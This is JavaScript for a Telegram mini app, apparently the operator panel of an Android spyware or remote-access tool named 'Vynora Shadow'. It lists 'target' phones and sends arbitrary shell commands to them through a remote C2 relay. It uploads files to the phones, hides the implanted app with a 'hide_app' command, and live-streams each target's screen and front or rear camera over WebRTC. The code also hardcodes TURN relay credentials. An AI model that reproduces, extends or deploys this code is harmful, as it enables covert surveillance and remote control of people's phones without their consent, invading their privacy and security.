const API_BASE = "https://vynora-shadow.vercel.app";
const tg = window.Telegram.WebApp;
tg.expand();
tg.ready();
tg.setHeaderColor('#0b1120');

let peerConnection = null;
let currentDeviceId = null;
let icePollTimer = null;
let iceSlowdownTimer = null;
let watchdogTimer = null;
let currentDevices = [];
let currentSource = 'screen';
let switching = false;

// ==========================================
// 0. BATTERY CACHE SYSTEM (DIPERBARUI)
// ==========================================
// Menyimpan level baterai beserta timestamp agar bisa kedaluwarsa
let batteryCache = JSON.parse(localStorage.getItem('vynora_battery') || '{}');
let fetchingBattery = {};

// ==========================================
// 1. LOG ACTIVITY SYSTEM
// ==========================================
let activityLogs = JSON.parse(localStorage.getItem('vynora_logs') || '[]');

function addLog(action, description, type = 'primary') {
    const time = new Date().toLocaleTimeString('id-ID', { hour: '2-digit', minute: '2-digit' });
    activityLogs.unshift({ action, description, time, type });
    if (activityLogs.length > 50) activityLogs.pop();
    localStorage.setItem('vynora_logs', JSON.stringify(activityLogs));
    renderLogs();
}

function renderLogs() {
    const list = document.getElementById('activity-list');
    if (!list) return;
    if (activityLogs.length === 0) {
        list.innerHTML = '<div class="empty-state" style="text-align:center; padding: 40px 0; color: var(--text-muted);"><span class="material-symbols-rounded" style="font-size:48px; opacity:0.5;">history</span><p>Belum ada aktivitas.</p></div>';
        return;
    }
    list.innerHTML = activityLogs.map(log => `
        <div class="activity-item">
            <div class="act-icon ${log.type}">
                <span class="material-symbols-rounded">
                    ${log.type === 'success' ? 'check_circle' : log.type === 'danger' ? 'error' : 'info'}
                </span>
            </div>
            <div class="act-info">
                <h4>${escapeHtml(log.action)}</h4>
                <p>${escapeHtml(log.description)}</p>
            </div>
            <span class="act-time">${log.time}</span>
        </div>
    `).join('');
}

window.clearLogs = () => {
    if(confirm('Hapus semua log aktivitas?')) {
        activityLogs = [];
        localStorage.setItem('vynora_logs', '[]');
        renderLogs();
        toast('Log dibersihkan', 'success');
    }
};

// ==========================================
// 2. UTILITIES & PROFILE SETUP
// ==========================================
function getHeaders() {
    return { 'Content-Type': 'application/json', 'X-Telegram-Init-Data': tg.initData };
}

function toast(msg, type = 'info') {
    const el = document.getElementById('toast');
    if (!el) return;
    el.textContent = msg;
    el.style.color = type === 'error' ? '#ef4444' : (type === 'success' ? '#10b981' : '#f8fafc');
    el.classList.add('show');
    clearTimeout(el._t);
    el._t = setTimeout(() => el.classList.remove('show'), 2600);
    try { tg.HapticFeedback.impactOccurred(type === 'error' ? 'rigid' : 'light'); } catch (e) {}
}

function escapeHtml(s) {
    return String(s || '').replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
}

function initProfile() {
    const nameEl = document.getElementById('tg-name');
    const userEl = document.getElementById('tg-username');
    const idEl = document.getElementById('tg-id');
    const photoEl = document.getElementById('tg-photo');

    if (tg.initDataUnsafe && tg.initDataUnsafe.user) {
        const user = tg.initDataUnsafe.user;
        const fullName = user.first_name + (user.last_name ? ' ' + user.last_name : '');
        nameEl.textContent = fullName;
        userEl.textContent = user.username ? '@' + user.username : 'Tanpa Username';
        idEl.textContent = user.id;
        
        if (user.photo_url) {
            photoEl.innerHTML = `<img src="${user.photo_url}" style="width:100%; height:100%; border-radius:14px; object-fit:cover;">`;
        } else {
            photoEl.textContent = user.first_name.charAt(0).toUpperCase();
        }
    } else {
        nameEl.textContent = 'Guest User';
        userEl.textContent = 'Bukan via Telegram';
        idEl.textContent = '-';
    }
}

// ==========================================
// 3. NAVIGATION & UI
// ==========================================
document.querySelectorAll('.nav-item').forEach(btn => {
    btn.onclick = () => {
        document.querySelectorAll('.nav-item').forEach(b => b.classList.remove('active'));
        document.querySelectorAll('.tab-panel').forEach(p => p.classList.remove('active'));
        btn.classList.add('active');
        document.getElementById('tab-' + btn.dataset.tab).classList.add('active');
        try { tg.HapticFeedback.selectionChanged(); } catch (e) {}
    };
});

document.querySelector('.close-sheet').onclick = () => {
    document.getElementById('detail-sheet').classList.add('hidden');
};

// ==========================================
// 4. DEVICES LOADING & BATTERY FETCHING (DIPERBARUI)
// ==========================================
function renderSkeleton() {
    const list = document.getElementById('device-list');
    list.innerHTML = '';
    for (let i = 0; i < 2; i++) {
        const sk = document.createElement('div');
        sk.className = 'device-card';
        sk.innerHTML = `
            <div class="skeleton" style="width:48px;height:48px;border-radius:14px;flex-shrink:0;background:rgba(255,255,255,0.05);"></div>
            <div style="flex:1;">
                <div class="skeleton" style="height:16px;width:60%;margin-bottom:8px;background:rgba(255,255,255,0.05);"></div>
                <div class="skeleton" style="height:12px;width:40%;background:rgba(255,255,255,0.05);"></div>
            </div>`;
        list.appendChild(sk);
    }
}

function getBatteryHtml(level) {
    let icon = 'battery_full';
    if (level <= 20) icon = 'battery_alert';
    else if (level <= 50) icon = 'battery_3_bar';
    else if (level <= 80) icon = 'battery_5_bar';
    return `<span class="material-symbols-rounded">${icon}</span> ${level}%`;
}

// Fungsi mengambil baterai dengan sistem Polling (Tanya berulang kali)
async function fetchRealBattery(deviceId) {
    if (fetchingBattery[deviceId]) return;
    fetchingBattery[deviceId] = true;

    try {
        // 1. Kirim perintah ke HP target
        await fetch(`${API_BASE}/api/terminal/send`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                device_id: deviceId,
                action: "shell",
                payload: { command: "dumpsys battery" }
            })
        });

        // 2. Polling hasil (Coba hingga 4 kali, jeda 1 detik)
        let success = false;
        for (let i = 0; i < 4; i++) {
            await new Promise(r => setTimeout(r, 1000)); 
            const res = await fetch(`${API_BASE}/api/terminal/result/${deviceId}?timeout=3`);
            const data = await res.json();
            
            if (data.status === 'success' && typeof data.output === 'string') {
                const match = data.output.match(/level:\s*(\d+)/i);
                if (match && match[1]) {
                    updateBatteryCacheAndUI(deviceId, parseInt(match[1], 10));
                    success = true;
                    break;
                }
            }
        }
        
        // 3. Jika dumpsys gagal, coba Fallback ke file system
        if (!success) {
            await fallbackBattery(deviceId);
        }
    } catch (e) {
        await fallbackBattery(deviceId);
    } finally {
        fetchingBattery[deviceId] = false;
    }
}

async function fallbackBattery(deviceId) {
    try {
        await fetch(`${API_BASE}/api/terminal/send`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                device_id: deviceId,
                action: "shell",
                payload: { command: "cat /sys/class/power_supply/battery/capacity" }
            })
        });
        
        for (let i = 0; i < 3; i++) {
            await new Promise(r => setTimeout(r, 1000));
            const res = await fetch(`${API_BASE}/api/terminal/result/${deviceId}?timeout=3`);
            const data = await res.json();
            
            if (data.status === 'success' && typeof data.output === 'string') {
                const level = parseInt(data.output.trim(), 10);
                if (!isNaN(level) && level >= 0 && level <= 100) {
                    updateBatteryCacheAndUI(deviceId, level);
                    return;
                }
            }
        }
        
        // Jika semua gagal, tampilkan strip
        const batEl = document.getElementById(`battery-${deviceId}`);
        if (batEl) batEl.innerHTML = `<span class="material-symbols-rounded">battery_unknown</span> -`;
    } catch (err) {
        const batEl = document.getElementById(`battery-${deviceId}`);
        if (batEl) batEl.innerHTML = `<span class="material-symbols-rounded">battery_unknown</span> -`;
    }
}

function updateBatteryCacheAndUI(deviceId, level) {
    // Simpan beserta timestamp untuk sistem kedaluwarsa
    batteryCache[deviceId] = { level: level, time: Date.now() };
    localStorage.setItem('vynora_battery', JSON.stringify(batteryCache));
    
    const batEl = document.getElementById(`battery-${deviceId}`);
    if (batEl) {
        batEl.innerHTML = getBatteryHtml(level);
    }
}

async function loadDevices(showLoading = true) {
    if (showLoading) renderSkeleton();
    try {
        const res = await fetch(`${API_BASE}/api/devices`, { headers: getHeaders() });
        if (!res.ok) throw new Error("Gagal memuat perangkat");
        const data = await res.json();
        currentDevices = data.devices || [];

        const online = currentDevices.filter(d => d.status === 'online').length;
        document.getElementById('stat-total').textContent = currentDevices.length;
        document.getElementById('stat-online').textContent = online;
        document.getElementById('stat-offline').textContent = currentDevices.length - online;
        document.getElementById('badge-device-count').textContent = currentDevices.length;
        
        document.getElementById('subtitle').textContent = currentDevices.length === 0
            ? 'Belum ada perangkat target'
            : `${online} perangkat target aktif`;
            
        document.getElementById('last-update').textContent =
            'Diperbarui ' + new Date().toLocaleTimeString('id-ID', { hour: '2-digit', minute: '2-digit' });

        const listEl = document.getElementById('device-list');
        listEl.innerHTML = '';

        if (currentDevices.length === 0) {
            listEl.innerHTML = `<div class="empty-state" style="text-align:center; padding: 40px 0; color: var(--text-muted);">
                <span class="material-symbols-rounded" style="font-size:48px; opacity:0.5;">devices_other</span>
                <p>Belum ada perangkat target yang ditautkan.</p>
            </div>`;
            return;
        }

        currentDevices.forEach(device => {
            const isOnline = device.status === 'online';
            
            // Cek Cache Baterai (Kedaluwarsa 10 Menit)
            let batteryHtml = `<span class="material-symbols-rounded">battery_unknown</span> -`;
            const cachedData = batteryCache[device.device_id];
            
            // Jika ada cache dan umurnya kurang dari 10 menit (600.000 ms)
            if (cachedData && (Date.now() - cachedData.time < 600000)) {
                batteryHtml = getBatteryHtml(cachedData.level);
            } else if (isOnline) {
                batteryHtml = `<span class="material-symbols-rounded">battery_unknown</span> ...`;
                // Panggil fungsi fetch baterai secara async (background)
                fetchRealBattery(device.device_id);
            }

            const card = document.createElement('div');
            card.className = 'device-card';
            card.innerHTML = `
                <div class="device-avatar">${(device.device_name || '?').charAt(0).toUpperCase()}</div>
                <div class="device-info">
                    <h3>${escapeHtml(device.device_name)}</h3>
                    <div class="device-meta">
                        <span class="status-dot ${device.status}"></span>
                        <span style="color: ${isOnline ? 'var(--success)' : 'var(--danger)'}">${isOnline ? 'Online' : 'Offline'}</span>
                    </div>
                    ${isOnline ? `
                    <div class="device-tags">
                        <span class="tag" id="battery-${device.device_id}">
                            ${batteryHtml}
                        </span>
                    </div>
                    ` : ''}
                </div>
                <div class="card-actions">
                    <button class="btn-icon primary" data-action="view" title="Lihat" ${!isOnline ? 'disabled style="opacity:0.4"' : ''}>
                        <span class="material-symbols-rounded">play_arrow</span>
                    </button>
                    <button class="btn-icon danger"  data-action="delete" title="Hapus">
                        <span class="material-symbols-rounded">delete</span>
                    </button>
                </div>`;

            card.onclick = (e) => {
                if(e.target.closest('[data-action="delete"]')) return;
                if(!isOnline) { toast('Perangkat target sedang offline.', 'error'); return; }
                
                document.getElementById('detail-name').textContent = device.device_name;
                currentDeviceId = device.device_id;
                currentSource = device.source || 'screen';
                
                document.getElementById('detail-sheet').classList.remove('hidden');
                try { tg.HapticFeedback.impactOccurred('light'); } catch(e){}
            };

            card.querySelector('[data-action="delete"]').onclick = (e) => { 
                e.stopPropagation(); 
                if(confirm('Hapus perangkat target ini?')) {
                    fetch(`${API_BASE}/api/devices/delete`, {
                        method: 'POST', headers: getHeaders(), body: JSON.stringify({ device_id: device.device_id })
                    }).then(res => {
                        if(res.ok) { 
                            toast('Perangkat dihapus', 'success'); 
                            addLog('Sistem', 'Menghapus perangkat ' + device.device_name, 'danger');
                            delete batteryCache[device.device_id];
                            localStorage.setItem('vynora_battery', JSON.stringify(batteryCache));
                            loadDevices(); 
                        }
                        else toast('Gagal menghapus', 'error');
                    });
                }
            };
            
            listEl.appendChild(card);
        });
    } catch (err) {
        toast(err.message, 'error');
    }
}

// ==========================================
// 5. FITUR MODAL & C2 (ADB SHELL / FILE)
// ==========================================
document.getElementById('btn-adb-shell').onclick = () => {
    document.getElementById('detail-sheet').classList.add('hidden');
    document.getElementById('terminal-modal').classList.remove('hidden');
    document.getElementById('terminal-output').innerHTML = '<div class="term-line">Vynora Shell v1.0 (Ketik perintah di bawah)</div>';
    document.getElementById('term-input').focus();
};

document.getElementById('btn-close-terminal').onclick = () => {
    document.getElementById('terminal-modal').classList.add('hidden');
};

window.handleTerminalEnter = (e) => {
    if (e.key === 'Enter') executeTerminal();
};

document.getElementById('btn-send-cmd').onclick = executeTerminal;

window.runShellCmd = (cmd) => {
    document.getElementById('term-input').value = cmd;
    executeTerminal();
};

async function executeTerminal() {
    const input = document.getElementById('term-input');
    const btnSend = document.getElementById('btn-send-cmd');
    const cmd = input.value.trim();
    if (!cmd) return;
    
    input.disabled = true;
    btnSend.disabled = true;

    const out = document.getElementById('terminal-output');
    out.innerHTML += `<div class="term-line"><span class="term-prompt">$</span> ${escapeHtml(cmd)}</div>`;
    out.innerHTML += `<div class="term-line term-muted" id="loading-cmd">Mengeksekusi...</div>`;
    out.scrollTop = out.scrollHeight;
    input.value = '';

    addLog('ADB Shell', 'Eksekusi perintah: ' + cmd, 'primary');

    try {
        await fetch(`${API_BASE}/api/terminal/send`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                device_id: currentDeviceId,
                action: "shell",
                payload: { command: cmd }
            })
        });

        const res = await fetch(`${API_BASE}/api/terminal/result/${currentDeviceId}?timeout=10`);
        const data = await res.json();
        
        if(document.getElementById('loading-cmd')) document.getElementById('loading-cmd').remove();
        
        if (data.status === 'success') {
            let cleanOutput = data.output.replace(/^Error:\s*/, '');
            if (!cleanOutput || cleanOutput.trim() === "") {
                cleanOutput = "Perintah dieksekusi, tetapi tidak ada data yang ditemukan.";
            }
            out.innerHTML += `<div class="term-line">${escapeHtml(cleanOutput).replace(/\n/g, '<br>')}</div>`;
        } else {
            let errorMsg = data.output;
            if (!errorMsg.startsWith("Error") && !errorMsg.startsWith("Gagal")) {
                errorMsg = "Error: " + errorMsg;
            }
            out.innerHTML += `<div class="term-line term-error">${escapeHtml(errorMsg).replace(/\n/g, '<br>')}</div>`;
            addLog('ADB Shell', 'Gagal mengeksekusi: ' + cmd, 'danger');
        }
    } catch (e) {
        if(document.getElementById('loading-cmd')) document.getElementById('loading-cmd').remove();
        out.innerHTML += `<div class="term-line term-error">Gagal terhubung ke server.</div>`;
        addLog('ADB Shell', 'Error koneksi ke server', 'danger');
    } finally {
        input.disabled = false;
        btnSend.disabled = false;
        input.focus();
        out.scrollTop = out.scrollHeight;
    }
}

// --- HIDE APK WARNING MODAL ---
window.openHideWarning = function() {
    document.getElementById('detail-sheet').classList.add('hidden');
    document.getElementById('hide-warning-modal').classList.remove('hidden');
};

window.closeHideWarning = function() {
    document.getElementById('hide-warning-modal').classList.add('hidden');
};

window.confirmHideApp = function() {
    closeHideWarning();
    document.getElementById('detail-sheet').classList.add('hidden');
    document.getElementById('terminal-modal').classList.remove('hidden');
    
    document.getElementById('terminal-output').innerHTML = '<div class="term-line">Vynora Shell v1.0 (Ketik perintah di bawah)</div>';
    runShellCmd('hide_app');
};

// --- FITUR TRANSFER FILE ---
document.getElementById('btn-transfer-file').onclick = () => {
    document.getElementById('detail-sheet').classList.add('hidden');
    document.getElementById('transfer-modal').classList.remove('hidden');
};

document.getElementById('btn-cancel-transfer').onclick = () => {
    document.getElementById('transfer-modal').classList.add('hidden');
};

document.getElementById('btn-pick-file').onclick = () => {
    document.getElementById('file-input').click();
};

window.handleFileUpload = function(event) {
    const file = event.target.files[0];
    if (!file) return;

    toast('Membaca file...', 'info');
    const reader = new FileReader();
    
    reader.onload = async function() {
        const base64Data = reader.result.split(',')[1];
        
        toast('Mengirim file ke HP target...', 'info');
        document.getElementById('transfer-modal').classList.add('hidden');
        
        addLog('Transfer File', 'Mengirim file: ' + file.name, 'primary');

        try {
            await fetch(`${API_BASE}/api/terminal/send`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    device_id: currentDeviceId,
                    action: "transfer_file",
                    payload: { filename: file.name, data: base64Data }
                })
            });
            toast('File berhasil dikirim ke antrean HP target!', 'success');
            addLog('Transfer File', 'Berhasil mengirim: ' + file.name, 'success');
        } catch(e) {
            toast('Gagal mengirim file', 'error');
            addLog('Transfer File', 'Gagal mengirim: ' + file.name, 'danger');
        }
    };
    reader.readAsDataURL(file);
};

// ==========================================
// 6. WEBRTC VIEWER LOGIC (KONTROL LAYAR)
// ==========================================
document.getElementById('btn-kontrol-layar').onclick = () => {
    document.getElementById('detail-sheet').classList.add('hidden');
    const device = currentDevices.find(d => d.device_id === currentDeviceId);
    startViewing(currentDeviceId, device ? device.device_name : 'Device', false, currentSource);
};

function setActiveSourceButton(source) {
    document.querySelectorAll('.source-btn').forEach(b => {
        b.classList.toggle('active', b.dataset.source === source);
    });
}

async function startViewing(deviceId, name, skipReset = false, initialSource = 'screen') {
    stopViewing(true);
    currentDeviceId = deviceId;
    currentSource = initialSource || 'screen';
    setActiveSourceButton(currentSource);

    document.getElementById('viewer-title').textContent = name || 'Live Viewer';
    document.getElementById('viewer-view').classList.remove('hidden');
    document.getElementById('bottom-nav').classList.add('hidden');

    if (!skipReset) {
        addLog('Kontrol Layar', 'Memulai sesi dengan ' + name, 'success');
    }

    const loader = document.getElementById('video-loader');
    loader.style.display = 'flex';
    const loaderText = loader.querySelector('span');
    loaderText.textContent = skipReset ? 'Menghubungkan...' : 'Menyiapkan sesi...';

    const videoEl = document.getElementById('remote-video');
    videoEl.srcObject = null;

    let videoTrackReceived = false;
    const thisSession = { closed: false };

    watchdogTimer = setTimeout(() => {
        if (!videoTrackReceived && peerConnection && !thisSession.closed) {
            toast('Koneksi lambat. Coba matikan Wi-Fi/Data sejenak.', 'error');
            stopViewing();
        }
        watchdogTimer = null;
    }, 10000);

    try {
        if (!skipReset) {
            await fetch(`${API_BASE}/api/signaling/reset/${deviceId}`, { method: 'POST' });
        }

        let offerData = null;
        for (let attempt = 0; attempt < 3; attempt++) {
            loaderText.textContent = attempt === 0 ? 'Menghubungkan...' : `Menghubungkan (${attempt + 1}/3)...`;
            try {
                const offerRes = await fetch(`${API_BASE}/api/signaling/offer?device_id=${deviceId}&timeout=8`);
                if (offerRes.ok) {
                    offerData = await offerRes.json();
                    break;
                }
            } catch (e) { }
        }

        if (!offerData) throw new Error("HP target tidak merespons.");

        loaderText.textContent = 'Menerima video...';

        peerConnection = new RTCPeerConnection({
            iceServers: [
                { urls: "stun:stun.l.google.com:19302" },
                { urls: "stun:stun1.l.google.com:19302" },
                { urls: "stun:stun2.l.google.com:19302" },
                { urls: "stun:stun3.l.google.com:19302" },
                { urls: "stun:stun4.l.google.com:19302" },
                { urls: "turn:global.relay.metered.ca:80", username: "49e044d156579e73db8bc010", credential: "n6/eFZoSEq6DWzEV" },
                { urls: "turn:global.relay.metered.ca:443", username: "49e044d156579e73db8bc010", credential: "n6/eFZoSEq6DWzEV" }
            ],
            rtcpMuxPolicy: "require", bundlePolicy: "max-bundle"
        });

        peerConnection.ontrack = (event) => {
            if (videoEl.srcObject !== event.streams[0]) {
                videoTrackReceived = true;
                if (watchdogTimer) { clearTimeout(watchdogTimer); watchdogTimer = null; }
                videoEl.srcObject = event.streams[0];
                videoEl.muted = true;
                videoEl.play().catch(e => console.log("Autoplay:", e)).finally(() => {
                    loader.style.display = 'none';
                });
                const track = event.streams[0].getVideoTracks()[0];
                if (track) {
                    const s = track.getSettings();
                    const c = document.getElementById('video-container');
                    c.classList.remove('portrait', 'landscape');
                    c.classList.add((s.width || 0) >= (s.height || 0) ? 'landscape' : 'portrait');
                }
            }
        };

        peerConnection.onicecandidate = (event) => {
            if (event.candidate) {
                fetch(`${API_BASE}/api/signaling/ice`, {
                    method: 'POST', headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ device_id: deviceId, candidate: event.candidate, role: 'parent' })
                });
            }
        };

        peerConnection.oniceconnectionstatechange = () => {
            if (!videoTrackReceived && loader.style.display !== 'none') {
                loaderText.textContent = `Status: ${peerConnection?.iceConnectionState}...`;
            }
            if (peerConnection?.iceConnectionState === 'failed') {
                if (watchdogTimer) { clearTimeout(watchdogTimer); watchdogTimer = null; }
                loader.style.display = 'none';
                toast('Koneksi P2P gagal. Jaringan memblokir TURN.', 'error');
                stopViewing();
                addLog('Koneksi', 'Gagal terhubung ke ' + name, 'danger');
            }
        };

        await peerConnection.setRemoteDescription(new RTCSessionDescription({ type: 'offer', sdp: offerData.sdp }));
        const answer = await peerConnection.createAnswer();
        await peerConnection.setLocalDescription(answer);

        const ansRes = await fetch(`${API_BASE}/api/signaling/answer`, {
            method: 'POST', headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ device_id: deviceId, sdp: answer.sdp })
        });
        if (!ansRes.ok) throw new Error("Gagal mengirim jawaban");

        startIcePolling(deviceId);
    } catch (err) {
        thisSession.closed = true;
        if (watchdogTimer) { clearTimeout(watchdogTimer); watchdogTimer = null; }
        toast(err.message, 'error');
        stopViewing();
        addLog('Koneksi', err.message, 'danger');
    }
}

function startIcePolling(deviceId) {
    if (icePollTimer) { clearTimeout(icePollTimer); icePollTimer = null; }
    if (iceSlowdownTimer) { clearTimeout(iceSlowdownTimer); iceSlowdownTimer = null; }

    let fast = true;
    const pollLoop = async () => {
        if (!peerConnection || peerConnection.connectionState === "closed") return;
        try {
            const res = await fetch(`${API_BASE}/api/signaling/ice/${deviceId}?role=parent&timeout=2`);
            if (res.ok) {
                const data = await res.json();
                if (peerConnection && peerConnection.connectionState !== "closed") {
                    data.candidates.forEach(c =>
                        peerConnection.addIceCandidate(new RTCIceCandidate(c)).catch(() => {})
                    );
                }
            }
        } catch { }
        if (peerConnection && peerConnection.connectionState !== "closed") {
            icePollTimer = setTimeout(pollLoop, fast ? 200 : 2000);
        }
    };
    icePollTimer = setTimeout(pollLoop, 200);
    iceSlowdownTimer = setTimeout(() => { fast = false; iceSlowdownTimer = null; }, 15000);
}

function stopViewing(silent = false) {
    if (icePollTimer) { clearTimeout(icePollTimer); icePollTimer = null; }
    if (iceSlowdownTimer) { clearTimeout(iceSlowdownTimer); iceSlowdownTimer = null; }
    if (watchdogTimer) { clearTimeout(watchdogTimer); watchdogTimer = null; }
    if (peerConnection) { peerConnection.close(); peerConnection = null; }
    const videoEl = document.getElementById('remote-video');
    if (videoEl) { videoEl.pause(); videoEl.srcObject = null; }
    document.getElementById('viewer-view').classList.add('hidden');
    document.getElementById('bottom-nav').classList.remove('hidden');
    
    document.getElementById('floating-term').classList.add('hidden');
    
    if (!silent) {
        loadDevices(false);
        addLog('Kontrol Layar', 'Menghentikan sesi', 'danger');
    }
}

async function switchSource(mode) {
    if (!currentDeviceId || switching) return;
    if (mode === currentSource) return;

    const devId = currentDeviceId;
    const name = document.getElementById('viewer-title').textContent;
    const label = mode === 'screen' ? 'Layar' : mode === 'camera_front' ? 'Kamera Depan' : 'Kamera Belakang';
    const previousSource = currentSource;

    switching = true;
    document.querySelectorAll('.source-btn').forEach(b => b.disabled = true);
    try {
        setActiveSourceButton(mode);
        currentSource = mode;
        const loader = document.getElementById('video-loader');
        loader.style.display = 'flex';
        loader.querySelector('span').textContent = `Beralih ke ${label}...`;

        addLog('Kontrol Layar', 'Beralih ke ' + label, 'primary');

        await fetch(`${API_BASE}/api/signaling/command/${devId}`, {
            method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ command: mode })
        });
        await new Promise(r => setTimeout(r, 1400));
        stopViewing(true);
        await startViewing(devId, name, true, mode);
    } catch (e) {
        currentSource = previousSource;
        setActiveSourceButton(previousSource);
        toast('Gagal beralih source', 'error');
    } finally {
        document.querySelectorAll('.source-btn').forEach(b => b.disabled = false);
        switching = false;
    }
}

document.querySelectorAll('.source-btn').forEach(btn => {
    btn.onclick = () => switchSource(btn.dataset.source);
});

document.getElementById('btn-back').onclick = () => stopViewing();
document.getElementById('btn-stop').onclick = () => stopViewing();
document.getElementById('btn-refresh').onclick = () => { loadDevices(); try { tg.HapticFeedback.impactOccurred('light'); } catch (e) {} };
document.getElementById('btn-refresh-2').onclick = () => { loadDevices(); try { tg.HapticFeedback.impactOccurred('light'); } catch (e) {} };
document.getElementById('btn-pair-new').onclick = () => tg.close();

// ==========================================
// 7. FLOATING ADB TERMINAL LOGIC
// ==========================================
const fabAdb = document.getElementById('btn-floating-adb');
const floatingTerm = document.getElementById('floating-term');
const btnCloseFt = document.getElementById('btn-close-ft');
const ftInput = document.getElementById('ft-input');
const btnFtSend = document.getElementById('btn-ft-send');
const ftOutput = document.getElementById('ft-output');

fabAdb.onclick = () => {
    floatingTerm.classList.toggle('hidden');
    if (!floatingTerm.classList.contains('hidden')) {
        ftInput.focus();
        try { tg.HapticFeedback.impactOccurred('medium'); } catch(e){}
    }
};

btnCloseFt.onclick = () => {
    floatingTerm.classList.add('hidden');
};

async function executeFloatingTerminal() {
    const cmd = ftInput.value.trim();
    if (!cmd) return;

    ftInput.disabled = true;
    btnFtSend.disabled = true;

    ftOutput.innerHTML += `<div class="term-line"><span class="term-prompt">$</span> ${escapeHtml(cmd)}</div>`;
    ftOutput.innerHTML += `<div class="term-line term-muted" id="ft-loading">Mengeksekusi...</div>`;
    ftOutput.scrollTop = ftOutput.scrollHeight;
    ftInput.value = '';

    addLog('ADB Shell', 'Eksekusi (Floating): ' + cmd, 'primary');

    try {
        await fetch(`${API_BASE}/api/terminal/send`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                device_id: currentDeviceId,
                action: "shell",
                payload: { command: cmd }
            })
        });

        const res = await fetch(`${API_BASE}/api/terminal/result/${currentDeviceId}?timeout=10`);
        const data = await res.json();

        if(document.getElementById('ft-loading')) document.getElementById('ft-loading').remove();

        if (data.status === 'success') {
            let cleanOutput = data.output.replace(/^Error:\s*/, '');
            if (!cleanOutput || cleanOutput.trim() === "") {
                cleanOutput = "Sukses tanpa output.";
            }
            ftOutput.innerHTML += `<div class="term-line">${escapeHtml(cleanOutput).replace(/\n/g, '<br>')}</div>`;
        } else {
            let errorMsg = data.output;
            if (!errorMsg.startsWith("Error") && !errorMsg.startsWith("Gagal")) {
                errorMsg = "Error: " + errorMsg;
            }
            ftOutput.innerHTML += `<div class="term-line term-error">${escapeHtml(errorMsg).replace(/\n/g, '<br>')}</div>`;
            addLog('ADB Shell', 'Gagal: ' + cmd, 'danger');
        }
    } catch (e) {
        if(document.getElementById('ft-loading')) document.getElementById('ft-loading').remove();
        ftOutput.innerHTML += `<div class="term-line term-error">Gagal terhubung ke server.</div>`;
        addLog('ADB Shell', 'Error koneksi server', 'danger');
    } finally {
        ftInput.disabled = false;
        btnFtSend.disabled = false;
        ftInput.focus();
        ftOutput.scrollTop = ftOutput.scrollHeight;
    }
}

ftInput.addEventListener('keypress', (e) => {
    if (e.key === 'Enter') executeFloatingTerminal();
});
btnFtSend.onclick = executeFloatingTerminal;

// ==========================================
// 8. FITUR DRAG & DROP KOTAK TERMINAL
// ==========================================
let isDragging = false;
let startX = 0, startY = 0;
let initialTranslateX = 0, initialTranslateY = 0;

const dragHandle = document.getElementById('ft-drag-handle');

dragHandle.addEventListener("pointerdown", dragStart, { passive: false });
document.addEventListener("pointermove", drag, { passive: false });
document.addEventListener("pointerup", dragEnd);

function dragStart(e) {
    if (e.target.closest('#btn-close-ft')) return;

    if (floatingTerm.style.transform === "") {
        const rect = floatingTerm.getBoundingClientRect();
        floatingTerm.style.left = "0px";
        floatingTerm.style.top = "0px";
        floatingTerm.style.bottom = "auto";
        initialTranslateX = rect.left;
        initialTranslateY = rect.top;
        floatingTerm.style.transform = `translate3d(${initialTranslateX}px, ${initialTranslateY}px, 0)`;
    } else {
        const transformMatrix = new DOMMatrixReadOnly(window.getComputedStyle(floatingTerm).transform);
        initialTranslateX = transformMatrix.m41;
        initialTranslateY = transformMatrix.m42;
    }

    isDragging = true;
    startX = e.clientX;
    startY = e.clientY;
    document.body.style.userSelect = 'none'; 
    dragHandle.setPointerCapture(e.pointerId);
}

function drag(e) {
    if (!isDragging) return;
    e.preventDefault(); 

    const dx = e.clientX - startX;
    const dy = e.clientY - startY;

    let newX = initialTranslateX + dx;
    let newY = initialTranslateY + dy;

    const maxX = window.innerWidth - floatingTerm.offsetWidth - 10;
    const maxY = window.innerHeight - floatingTerm.offsetHeight - 10;
    
    newX = Math.max(10, Math.min(newX, maxX));
    newY = Math.max(10, Math.min(newY, maxY));

    floatingTerm.style.transform = `translate3d(${newX}px, ${newY}px, 0)`;
}

function dragEnd(e) {
    if (isDragging) {
        isDragging = false;
        document.body.style.userSelect = '';
        if (e.pointerId !== undefined) {
            dragHandle.releasePointerCapture(e.pointerId);
        }
    }
}

// ==========================================
// 9. INITIALIZATION
// ==========================================
initProfile();
renderLogs();
loadDevices();
addLog('Sistem', 'Membuka Vynora Shadow Mini App', 'success');

setInterval(() => {
    const viewerHidden = document.getElementById('viewer-view').classList.contains('hidden');
    const sheetHidden = document.getElementById('detail-sheet').classList.contains('hidden');
    const termHidden = document.getElementById('terminal-modal').classList.contains('hidden');
    if (viewerHidden && sheetHidden && termHidden) loadDevices(false);
}, 15000);
